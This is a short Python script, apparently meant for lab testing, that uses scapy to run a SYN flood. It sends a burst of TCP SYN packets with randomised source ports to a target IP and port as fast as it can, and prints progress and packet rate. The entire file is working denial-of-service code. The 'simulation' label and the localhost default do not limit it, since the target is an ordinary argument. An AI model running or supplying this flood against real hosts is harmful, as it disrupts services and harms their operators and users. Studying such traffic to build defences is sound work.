"""
DDoS Simulation: SYN Flood Attack
Sends a large volume of TCP SYN packets to overwhelm the target
"""
from scapy.all import IP, TCP, send, RandShort
import time

def syn_flood(target_ip="127.0.0.1", target_port=80, packet_count=800, rate=0):
    """
    Simulate a SYN flood attack
    
    Args:
        target_ip: Target IP address
        target_port: Target port
        packet_count: Number of packets to send
        rate: Inter-packet delay (0 = maximum speed)
    """
    print(f"[*] Starting SYN Flood Attack")
    print(f"[*] Target: {target_ip}:{target_port}")
    print(f"[*] Packets: {packet_count}")
    print(f"[*] Rate: {'Maximum' if rate == 0 else f'{rate}s delay'}")
    
    start_time = time.time()
    
    # Create SYN packet with random source port
    pkt = IP(dst=target_ip)/TCP(sport=RandShort(), dport=target_port, flags="S")
    
    # Send packets
    send(pkt, count=packet_count, inter=rate, verbose=0)
    
    elapsed = time.time() - start_time
    print(f"[✓] SYN Flood completed in {elapsed:.2f} seconds")
    print(f"[✓] Rate: {packet_count/elapsed:.0f} packets/second")

if __name__ == "__main__":
    syn_flood()
